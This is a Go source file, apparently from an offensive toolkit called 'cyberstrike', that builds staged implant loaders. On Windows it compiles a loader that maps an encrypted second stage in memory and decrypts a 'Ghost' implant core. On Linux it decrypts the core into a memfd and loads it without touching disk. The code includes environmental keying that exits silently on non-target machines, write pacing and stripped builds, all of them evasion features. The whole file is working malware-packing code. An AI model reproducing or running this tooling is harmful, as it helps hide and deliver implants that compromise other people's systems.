// Package ghostbuild assembles the native Windows Ghost chain:
//
//	Stage-0 native PE (environment gate, package reader, key derivation,
//	              in-memory W^X PE mapper for Stage-1)
//	  -> sealed freestanding Stage-1 native PE (mapped in memory, decrypts the
//	     Go Ghost core and launches it)
//	    -> sealed Go Ghost Workhorse core
//
// The output is a single Windows x64 executable: the compiled Stage-0 PE plus
// an appended package ([header][sealed Stage-1][sealed core]) and a fixed-size
// footer. All package formats are shared with implant/ghost/common/ghost_abi.h.
package ghostbuild

import (
	"bytes"
	"context"
	"crypto/aes"
	"crypto/cipher"
	"crypto/rand"
	"crypto/sha256"
	"encoding/binary"
	"errors"
	"fmt"
	"os"
	"os/exec"
	"path/filepath"
	"regexp"
	"runtime"
	"strings"

	"golang.org/x/crypto/chacha20poly1305"
)

const (
	pkgMagic          = "CSGHOST1"
	footerMagic       = "CSGHOSTF"
	pkgVersion        = 1
	headerSize        = 56
	footerSize        = 32
	aadStage1         = "cyberstrike:stage1"
	aadCore           = "cyberstrike:stage2"
	keyBindingPrefix  = "cyberstrike-ghost-key-v1|"
	stage1KeyLabel    = "cyberstrike/ghost/stage1/v1"
	coreKeyLabel      = "cyberstrike/ghost/core/v1"
	stage1ImageBase   = 0x180000000
	maxCoreSize       = 192 << 20
	maxPackageSize    = 256 << 20
	stage1MachineFlag = "-Wl,-e,stage1_entry"
	// flagLinuxShared marks the Linux package layout (XChaCha20-Poly1305
	// sealed core; loader config precedes the sealed core).
	flagLinuxShared = uint32(1)
	// MaxDripDelayMs bounds the optional Stage-1 inter-chunk write pause.
	MaxDripDelayMs = 1000
	dripChunkBytes = 64 << 10
)

var envNameRE = regexp.MustCompile(`^[A-Za-z_][A-Za-z0-9_]*$`)

// Options configures one native Ghost package build.
type Options struct {
	// CorePath is the compiled Go Ghost Workhorse PE to wrap.
	CorePath string
	// OutputPath receives the native Stage-0 executable + appended package.
	OutputPath string
	// SourceRoot is the repository root containing implant/ghost/{common,
	// stage0,stage1}. When empty the current working directory is used.
	SourceRoot string
	// Compiler overrides the mingw-w64 gcc binary. When empty the
	// CYBERSTRIKE_GHOST_CC environment variable or auto-detection is used.
	Compiler string
	// EnvBindName + EnvBindValue enable environmental key binding: the
	// package master key is derived from the build-time value but only the
	// variable NAME is embedded; Stage-0 reads that variable at runtime and
	// derives the same key, exiting silently when the environment differs.
	EnvBindName  string
	EnvBindValue string
	// DripDelayMs pauses between 64 KiB chunks while Stage-1 writes the
	// decrypted core to its staging file (0 disables; max MaxDripDelayMs).
	DripDelayMs uint32
	// WorkDir holds intermediate compiler outputs. Empty uses a temp dir
	// that is removed before returning.
	WorkDir string
}

// Result reports the measured output layers.
type Result struct {
	OutputPath   string
	TotalBytes   int
	Stage0Bytes  int
	Stage1Bytes  int
	CoreBytes    int
	PackageBytes int
	EnvBound     bool
	DripDelayMs  uint32
}

// FindCompiler locates a mingw-w64 compatible C compiler for Windows x64.
func FindCompiler(override string) (string, error) {
	candidates := []string{}
	if strings.TrimSpace(override) != "" {
		candidates = append(candidates, strings.TrimSpace(override))
	}
	if env := strings.TrimSpace(os.Getenv("CYBERSTRIKE_GHOST_CC")); env != "" {
		candidates = append(candidates, env)
	}
	candidates = append(candidates, "x86_64-w64-mingw32-gcc")
	if strings.EqualFold(os.Getenv("GOOS"), "windows") || filepath.Separator == '\\' {
		candidates = append(candidates, "gcc")
	}
	for _, candidate := range candidates {
		if path, err := exec.LookPath(candidate); err == nil {
			return path, nil
		}
	}
	return "", errors.New("ghostbuild: no mingw-w64 gcc found (install x86_64-w64-mingw32-gcc or set CYBERSTRIKE_GHOST_CC / --ghost-cc)")
}

// DeriveKey matches ghost_derive_key in Stage-0: SHA-256(label || 0x00 || master).
func DeriveKey(master []byte, label string) []byte {
	h := sha256.New()
	h.Write([]byte(label))
	h.Write([]byte{0})
	h.Write(master)
	return h.Sum(nil)
}

// DeriveEnvMaster matches ghost_derive_master in Stage-0 for environment-bound
// packages: SHA-256("cyberstrike-ghost-key-v1|" || name || "|" || value).
func DeriveEnvMaster(name, value string) []byte {
	sum := sha256.Sum256([]byte(keyBindingPrefix + name + "|" + value))
	return append([]byte(nil), sum[:]...)
}

func sealLayer(key, plaintext []byte, aad string) ([]byte, error) {
	block, err := aes.NewCipher(key)
	if err != nil {
		return nil, err
	}
	gcm, err := cipher.NewGCM(block)
	if err != nil {
		return nil, err
	}
	nonce := make([]byte, gcm.NonceSize())
	if _, err := rand.Read(nonce); err != nil {
		return nil, err
	}
	sealed := gcm.Seal(nil, nonce, plaintext, []byte(aad))
	ctLen := len(sealed) - gcm.Overhead()
	tag := sealed[ctLen:]
	ct := sealed[:ctLen]
	out := make([]byte, 0, len(nonce)+len(tag)+len(ct))
	out = append(out, nonce...)
	out = append(out, tag...)
	out = append(out, ct...)
	return out, nil
}

func writeU32(buf *bytes.Buffer, v uint32) {
	var b [4]byte
	binary.LittleEndian.PutUint32(b[:], v)
	buf.Write(b[:])
}

func writeU64(buf *bytes.Buffer, v uint64) {
	var b [8]byte
	binary.LittleEndian.PutUint64(b[:], v)
	buf.Write(b[:])
}

func buildPackage(stage1Bytes, coreBytes []byte, master []byte) ([]byte, error) {
	k1 := DeriveKey(master, stage1KeyLabel)
	k2 := DeriveKey(master, coreKeyLabel)
	sealedStage1, err := sealLayer(k1, stage1Bytes, aadStage1)
	if err != nil {
		return nil, err
	}
	sealedCore, err := sealLayer(k2, coreBytes, aadCore)
	if err != nil {
		return nil, err
	}
	if len(sealedCore) > maxCoreSize {
		return nil, fmt.Errorf("ghostbuild: sealed core too large (%d bytes)", len(sealedCore))
	}
	stage1Off := uint64(headerSize)
	coreOff := stage1Off + uint64(len(sealedStage1))
	var hdr bytes.Buffer
	hdr.WriteString(pkgMagic)
	writeU32(&hdr, pkgVersion)
	writeU32(&hdr, 0) // flags
	writeU64(&hdr, stage1Off)
	writeU64(&hdr, uint64(len(sealedStage1)))
	writeU64(&hdr, coreOff)
	writeU64(&hdr, uint64(len(sealedCore)))
	writeU32(&hdr, 0)
	writeU32(&hdr, 0)
	if hdr.Len() != headerSize {
		return nil, fmt.Errorf("ghostbuild: internal header size %d != %d", hdr.Len(), headerSize)
	}
	out := make([]byte, 0, headerSize+len(sealedStage1)+len(sealedCore))
	out = append(out, hdr.Bytes()...)
	out = append(out, sealedStage1...)
	out = append(out, sealedCore...)
	if len(out) > maxPackageSize {
		return nil, fmt.Errorf("ghostbuild: package too large (%d bytes)", len(out))
	}
	return out, nil
}

func buildFooter(pkgOffset, pkgSize uint64) []byte {
	var buf bytes.Buffer
	buf.WriteString(footerMagic)
	writeU64(&buf, pkgOffset)
	writeU64(&buf, pkgSize)
	writeU32(&buf, pkgVersion)
	writeU32(&buf, 0)
	if buf.Len() != footerSize {
		panic("ghostbuild: footer size mismatch")
	}
	return buf.Bytes()
}

func renderConfigSource(master []byte, envBound bool, envName string) string {
	var b strings.Builder
	b.WriteString("/* Generated by internal/ghostbuild. Do not edit. */\n#include <wchar.h>\n")
	b.WriteString("const unsigned char cs_ghost_master_key[32] = {")
	for i, v := range master {
		if i > 0 {
			b.WriteString(",")
		}
		fmt.Fprintf(&b, "0x%02x", v)
	}
	b.WriteString("};\n")
	if envBound {
		b.WriteString("const int cs_ghost_env_bound = 1;\n")
		fmt.Fprintf(&b, "const char cs_ghost_env_name_utf8[] = %q;\n", envName)
		fmt.Fprintf(&b, "const wchar_t cs_ghost_env_name_w[] = L%q;\n", envName)
	} else {
		b.WriteString("const int cs_ghost_env_bound = 0;\n")
		b.WriteString("const char cs_ghost_env_name_utf8[] = \"\";\n")
		b.WriteString("const wchar_t cs_ghost_env_name_w[] = L\"\";\n")
	}
	return b.String()
}

func runCompiler(ctx context.Context, compiler string, args []string) error {
	cmd := exec.CommandContext(ctx, compiler, args...)
	var out limitedBuffer
	out.limit = 256 << 10
	cmd.Stdout = &out
	cmd.Stderr = &out
	if err := cmd.Run(); err != nil {
		if ctx.Err() != nil {
			return fmt.Errorf("compiler canceled: %w", ctx.Err())
		}
		return fmt.Errorf("%w\n%s", err, strings.TrimSpace(out.String()))
	}
	return nil
}

type limitedBuffer struct {
	buf   bytes.Buffer
	limit int
}

func (b *limitedBuffer) Write(p []byte) (int, error) {
	if b.buf.Len() < b.limit {
		remaining := b.limit - b.buf.Len()
		if len(p) > remaining {
			b.buf.Write(p[:remaining])
		} else {
			b.buf.Write(p)
		}
	}
	return len(p), nil
}

func (b *limitedBuffer) String() string { return b.buf.String() }

// Build compiles Stage-1, encrypts both layers with fresh keys, compiles the
// Stage-0 loader with the build key material and writes the final executable.
func Build(ctx context.Context, opts Options) (*Result, error) {
	if ctx == nil {
		ctx = context.Background()
	}
	if strings.TrimSpace(opts.CorePath) == "" || strings.TrimSpace(opts.OutputPath) == "" {
		return nil, errors.New("ghostbuild: CorePath and OutputPath are required")
	}
	if opts.DripDelayMs > MaxDripDelayMs {
		return nil, fmt.Errorf("ghostbuild: drip_delay_ms must be <= %d", MaxDripDelayMs)
	}
	compiler, err := FindCompiler(opts.Compiler)
	if err != nil {
		return nil, err
	}
	root := strings.TrimSpace(opts.SourceRoot)
	if root == "" {
		root, err = os.Getwd()
		if err != nil {
			return nil, err
		}
	}
	commonDir := filepath.Join(root, "implant", "ghost", "common")
	stage1Src := filepath.Join(root, "implant", "ghost", "stage1", "stage1.c")
	stage0Src := filepath.Join(root, "implant", "ghost", "stage0", "stage0.c")
	for _, required := range []string{commonDir, stage1Src, stage0Src} {
		if _, statErr := os.Stat(required); statErr != nil {
			return nil, fmt.Errorf("ghostbuild: missing source %s: %w", required, statErr)
		}
	}
	coreBytes, err := os.ReadFile(opts.CorePath)
	if err != nil {
		return nil, fmt.Errorf("ghostbuild: read core: %w", err)
	}
	if len(coreBytes) < 0x40 || coreBytes[0] != 'M' || coreBytes[1] != 'Z' {
		return nil, errors.New("ghostbuild: core is not a Windows PE executable")
	}
	if len(coreBytes) > maxCoreSize {
		return nil, fmt.Errorf("ghostbuild: core too large (%d bytes)", len(coreBytes))
	}

	envName := strings.TrimSpace(opts.EnvBindName)
	envBound := envName != ""
	var master []byte
	if envBound {
		if !envNameRE.MatchString(envName) {
			return nil, fmt.Errorf("ghostbuild: invalid env bind name %q", envName)
		}
		if opts.EnvBindValue == "" {
			return nil, errors.New("ghostbuild: env bind value is required when EnvBindName is set")
		}
		master = DeriveEnvMaster(envName, opts.EnvBindValue)
	} else {
		master = make([]byte, 32)
		if _, err := rand.Read(master); err != nil {
			return nil, err
		}
	}

	workDir := strings.TrimSpace(opts.WorkDir)
	cleanupWork := false
	if workDir == "" {
		workDir, err = os.MkdirTemp("", "cs-ghostbuild-*")
		if err != nil {
			return nil, err
		}
		cleanupWork = true
	} else if err := os.MkdirAll(workDir, 0o700); err != nil {
		return nil, err
	}
	if cleanupWork {
		defer os.RemoveAll(workDir)
	}

	stage1Out := filepath.Join(workDir, "stage1.dll")
	stage1Args := []string{
		"-O2", "-s", "-ffreestanding", "-fno-stack-protector", "-fno-asynchronous-unwind-tables",
		"-fno-ident", "-fno-builtin", "-fno-tree-loop-distribute-patterns", "-mno-stack-arg-probe",
		"-fPIC", "-shared", "-nostdlib", "-nodefaultlibs", stage1MachineFlag,
		fmt.Sprintf("-Wl,--image-base,0x%x", stage1ImageBase),
	}
	stage1Args = append(stage1Args, stage1DripFlags(opts.DripDelayMs)...)
	stage1Args = append(stage1Args, "-I", commonDir, "-o", stage1Out, stage1Src)
	if err := runCompiler(ctx, compiler, stage1Args); err != nil {
		return nil, fmt.Errorf("ghostbuild: compile stage1: %w", err)
	}
	stage1Bytes, err := os.ReadFile(stage1Out)
	if err != nil {
		return nil, err
	}
	if len(stage1Bytes) < 0x40 || stage1Bytes[0] != 'M' || stage1Bytes[1] != 'Z' {
		return nil, errors.New("ghostbuild: stage1 compiler produced a non-PE output")
	}

	pkg, err := buildPackage(stage1Bytes, coreBytes, master)
	if err != nil {
		return nil, err
	}

	cfgPath := filepath.Join(workDir, "ghost_config.c")
	if err := os.WriteFile(cfgPath, []byte(renderConfigSource(master, envBound, envName)), 0o600); err != nil {
		return nil, err
	}
	stage0Out := filepath.Join(workDir, "stage0.exe")
	stage0Args := []string{
		"-O2", "-s", "-DCS_GHOST_PACKAGED", "-I", commonDir,
		"-o", stage0Out, stage0Src, cfgPath, "-lbcrypt",
	}
	if err := runCompiler(ctx, compiler, stage0Args); err != nil {
		return nil, fmt.Errorf("ghostbuild: compile stage0: %w", err)
	}
	stage0Bytes, err := os.ReadFile(stage0Out)
	if err != nil {
		return nil, err
	}
	if len(stage0Bytes) < 0x40 || stage0Bytes[0] != 'M' || stage0Bytes[1] != 'Z' {
		return nil, errors.New("ghostbuild: stage0 compiler produced a non-PE output")
	}

	footer := buildFooter(uint64(len(stage0Bytes)), uint64(len(pkg)))
	final := make([]byte, 0, len(stage0Bytes)+len(pkg)+len(footer))
	final = append(final, stage0Bytes...)
	final = append(final, pkg...)
	final = append(final, footer...)
	outDir := filepath.Dir(opts.OutputPath)
	if outDir != "." && outDir != "" {
		if err := os.MkdirAll(outDir, 0o700); err != nil {
			return nil, err
		}
	}
	if err := os.WriteFile(opts.OutputPath, final, 0o700); err != nil {
		return nil, err
	}
	return &Result{
		OutputPath: opts.OutputPath, TotalBytes: len(final), Stage0Bytes: len(stage0Bytes),
		Stage1Bytes: len(stage1Bytes), CoreBytes: len(coreBytes), PackageBytes: len(pkg), EnvBound: envBound,
		DripDelayMs: opts.DripDelayMs,
	}, nil
}

func stage1DripFlags(delayMs uint32) []string {
	return []string{
		fmt.Sprintf("-DCS_GHOST_DRIP_DELAY_MS=%du", delayMs),
		fmt.Sprintf("-DCS_GHOST_DRIP_CHUNK_BYTES=%du", dripChunkBytes),
	}
}

// sealLinuxLayer seals the Linux Ghost core with XChaCha20-Poly1305
// (24-byte nonce || ciphertext || 16-byte tag). The image is authenticated
// before decryption and only ever written into anonymous memfd storage.
func sealLinuxLayer(key, plaintext []byte, aad string) ([]byte, error) {
	aead, err := chacha20poly1305.NewX(key)
	if err != nil {
		return nil, err
	}
	nonce := make([]byte, aead.NonceSize())
	if _, err := rand.Read(nonce); err != nil {
		return nil, err
	}
	sealed := aead.Seal(nil, nonce, plaintext, []byte(aad))
	out := make([]byte, 0, len(nonce)+len(sealed))
	out = append(out, nonce...)
	out = append(out, sealed...)
	return out, nil
}

// buildLinuxPackage assembles the Linux Ghost package:
// [header][loader config][sealed core ELF]. Stage-1 is absent because the
// Linux Stage-0 loader decrypts the core and maps it into its own process via
// memfd + dlopen (or execs the memfd for legacy ET_EXEC cores).
//
// Loader config layout: [mode u8][payload]. mode 0 embeds the 32-byte lab
// master key (never the env bind value); mode 1 stores the env binding name
// only and derives the master from the runtime environment.
func buildLinuxPackage(coreBytes, master []byte, envName string, envBound bool) ([]byte, error) {
	var cfg []byte
	if envBound {
		if envName == "" || len(envName) > 255 {
			return nil, errors.New("ghostbuild: invalid Linux loader env bind name")
		}
		cfg = append([]byte{1}, []byte(envName)...)
	} else {
		if len(master) != 32 {
			return nil, errors.New("ghostbuild: Linux loader master key must be 32 bytes")
		}
		cfg = append([]byte{0}, master...)
	}
	k2 := DeriveKey(master, coreKeyLabel)
	sealedCore, err := sealLinuxLayer(k2, coreBytes, aadCore)
	if err != nil {
		return nil, err
	}
	if len(sealedCore) > maxCoreSize {
		return nil, fmt.Errorf("ghostbuild: sealed core too large (%d bytes)", len(sealedCore))
	}
	coreOff := uint64(headerSize + len(cfg))
	var hdr bytes.Buffer
	hdr.WriteString(pkgMagic)
	writeU32(&hdr, pkgVersion)
	writeU32(&hdr, flagLinuxShared)
	writeU64(&hdr, 0) // stage1_off (unused)
	writeU64(&hdr, 0) // stage1_len (unused)
	writeU64(&hdr, coreOff)
	writeU64(&hdr, uint64(len(sealedCore)))
	writeU32(&hdr, uint32(len(cfg)))
	writeU32(&hdr, 0)
	if hdr.Len() != headerSize {
		return nil, fmt.Errorf("ghostbuild: internal header size %d != %d", hdr.Len(), headerSize)
	}
	out := make([]byte, 0, int(coreOff)+len(sealedCore))
	out = append(out, hdr.Bytes()...)
	out = append(out, cfg...)
	out = append(out, sealedCore...)
	if len(out) > maxPackageSize {
		return nil, fmt.Errorf("ghostbuild: package too large (%d bytes)", len(out))
	}
	return out, nil
}

func findGoBinary() (string, error) {
	if env := strings.TrimSpace(os.Getenv("CYBERSTRIKE_GO")); env != "" {
		if path, err := exec.LookPath(env); err == nil {
			return path, nil
		}
		return "", fmt.Errorf("ghostbuild: CYBERSTRIKE_GO=%q not found", env)
	}
	path, err := exec.LookPath("go")
	if err != nil {
		return "", errors.New("ghostbuild: go toolchain not found for Linux Ghost memfd loader")
	}
	return path, nil
}

func linuxLoaderEnv() []string {
	out := make([]string, 0, len(os.Environ())+4)
	for _, kv := range os.Environ() {
		if strings.HasPrefix(kv, "GOOS=") || strings.HasPrefix(kv, "GOARCH=") ||
			strings.HasPrefix(kv, "CGO_ENABLED=") || strings.HasPrefix(kv, "GOTOOLCHAIN=") {
			continue
		}
		out = append(out, kv)
	}
	return append(out, "GOOS=linux", "GOARCH=amd64", "CGO_ENABLED=1", "GOTOOLCHAIN=local")
}

// BuildLinux builds the pure-memory Linux Ghost wrapper: a Go ELF Stage-0
// loader with an appended sealed Rust core ELF. At runtime the loader derives
// the key (embedded lab key or environment binding), decrypts the core into a
// sealed memfd, and loads an ET_DYN shared core in-process via dlopen +
// ghost_entry (falling back to exec via /proc/self/fd/N for legacy ET_EXEC
// cores). No temporary file is written to disk.
func BuildLinux(ctx context.Context, opts Options) (*Result, error) {
	if ctx == nil {
		ctx = context.Background()
	}
	if runtime.GOOS != "linux" || runtime.GOARCH != "amd64" {
		return nil, fmt.Errorf("ghostbuild: BuildLinux requires a linux/amd64 host with cgo (host is %s/%s)", runtime.GOOS, runtime.GOARCH)
	}
	if strings.TrimSpace(opts.CorePath) == "" || strings.TrimSpace(opts.OutputPath) == "" {
		return nil, errors.New("ghostbuild: CorePath and OutputPath are required")
	}
	if opts.DripDelayMs > MaxDripDelayMs {
		return nil, fmt.Errorf("ghostbuild: drip_delay_ms must be <= %d", MaxDripDelayMs)
	}
	root := strings.TrimSpace(opts.SourceRoot)
	if root == "" {
		var err error
		root, err = os.Getwd()
		if err != nil {
			return nil, err
		}
	}
	loaderDir := filepath.Join(root, "implant", "ghost", "loader-linux")
	if _, err := os.Stat(filepath.Join(loaderDir, "main.go")); err != nil {
		return nil, fmt.Errorf("ghostbuild: missing Linux loader source %s: %w", loaderDir, err)
	}
	coreBytes, err := os.ReadFile(opts.CorePath)
	if err != nil {
		return nil, fmt.Errorf("ghostbuild: read core: %w", err)
	}
	if len(coreBytes) < 64 || coreBytes[0] != 0x7f || coreBytes[1] != 'E' || coreBytes[2] != 'L' || coreBytes[3] != 'F' {
		return nil, errors.New("ghostbuild: core is not a Linux ELF image")
	}
	if len(coreBytes) > maxCoreSize {
		return nil, fmt.Errorf("ghostbuild: core too large (%d bytes)", len(coreBytes))
	}
	if binary.LittleEndian.Uint16(coreBytes[18:20]) != 0x3e {
		return nil, errors.New("ghostbuild: Linux Ghost core must be x86-64 (ELF machine 0x3e)")
	}
	envName := strings.TrimSpace(opts.EnvBindName)
	envBound := envName != ""
	var master []byte
	if envBound {
		if !envNameRE.MatchString(envName) {
			return nil, fmt.Errorf("ghostbuild: invalid env bind name %q", envName)
		}
		if opts.EnvBindValue == "" {
			return nil, errors.New("ghostbuild: env bind value is required when EnvBindName is set")
		}
		master = DeriveEnvMaster(envName, opts.EnvBindValue)
	} else {
		master = make([]byte, 32)
		if _, err := rand.Read(master); err != nil {
			return nil, err
		}
	}
	goBin, err := findGoBinary()
	if err != nil {
		return nil, err
	}
	workDir, err := os.MkdirTemp("", "cs-ghost-linux-*")
	if err != nil {
		return nil, err
	}
	defer os.RemoveAll(workDir)
	loaderOut := filepath.Join(workDir, "loader")
	// cgo exports csGhostLoaderTextSleep so the in-process core can hand off
	// deep-sleep code-page protection to the Go loader.
	ldflags := fmt.Sprintf("-s -w -X main.dripDelayMs=%d -linkmode=external -extldflags=-Wl,--export-dynamic", opts.DripDelayMs)
	cmd := exec.CommandContext(ctx, goBin, "build", "-trimpath", "-ldflags", ldflags, "-o", loaderOut, "./implant/ghost/loader-linux")
	cmd.Dir = root
	cmd.Env = linuxLoaderEnv()
	var out limitedBuffer
	out.limit = 256 << 10
	cmd.Stdout = &out
	cmd.Stderr = &out
	if err := cmd.Run(); err != nil {
		if ctx.Err() != nil {
			return nil, fmt.Errorf("ghostbuild: go build canceled: %w", ctx.Err())
		}
		return nil, fmt.Errorf("ghostbuild: build Linux loader: %w\n%s", err, strings.TrimSpace(out.String()))
	}
	loaderBytes, err := os.ReadFile(loaderOut)
	if err != nil {
		return nil, err
	}
	if len(loaderBytes) < 64 || loaderBytes[0] != 0x7f || loaderBytes[1] != 'E' || loaderBytes[2] != 'L' || loaderBytes[3] != 'F' {
		return nil, errors.New("ghostbuild: Linux loader compiler produced a non-ELF output")
	}
	pkg, err := buildLinuxPackage(coreBytes, master, envName, envBound)
	if err != nil {
		return nil, err
	}
	footer := buildFooter(uint64(len(loaderBytes)), uint64(len(pkg)))
	final := make([]byte, 0, len(loaderBytes)+len(pkg)+len(footer))
	final = append(final, loaderBytes...)
	final = append(final, pkg...)
	final = append(final, footer...)
	outDir := filepath.Dir(opts.OutputPath)
	if outDir != "." && outDir != "" {
		if err := os.MkdirAll(outDir, 0o700); err != nil {
			return nil, err
		}
	}
	if err := os.WriteFile(opts.OutputPath, final, 0o755); err != nil {
		return nil, err
	}
	return &Result{
		OutputPath: opts.OutputPath, TotalBytes: len(final), Stage0Bytes: len(loaderBytes),
		Stage1Bytes: 0, CoreBytes: len(coreBytes), PackageBytes: len(pkg), EnvBound: envBound,
		DripDelayMs: opts.DripDelayMs,
	}, nil
}
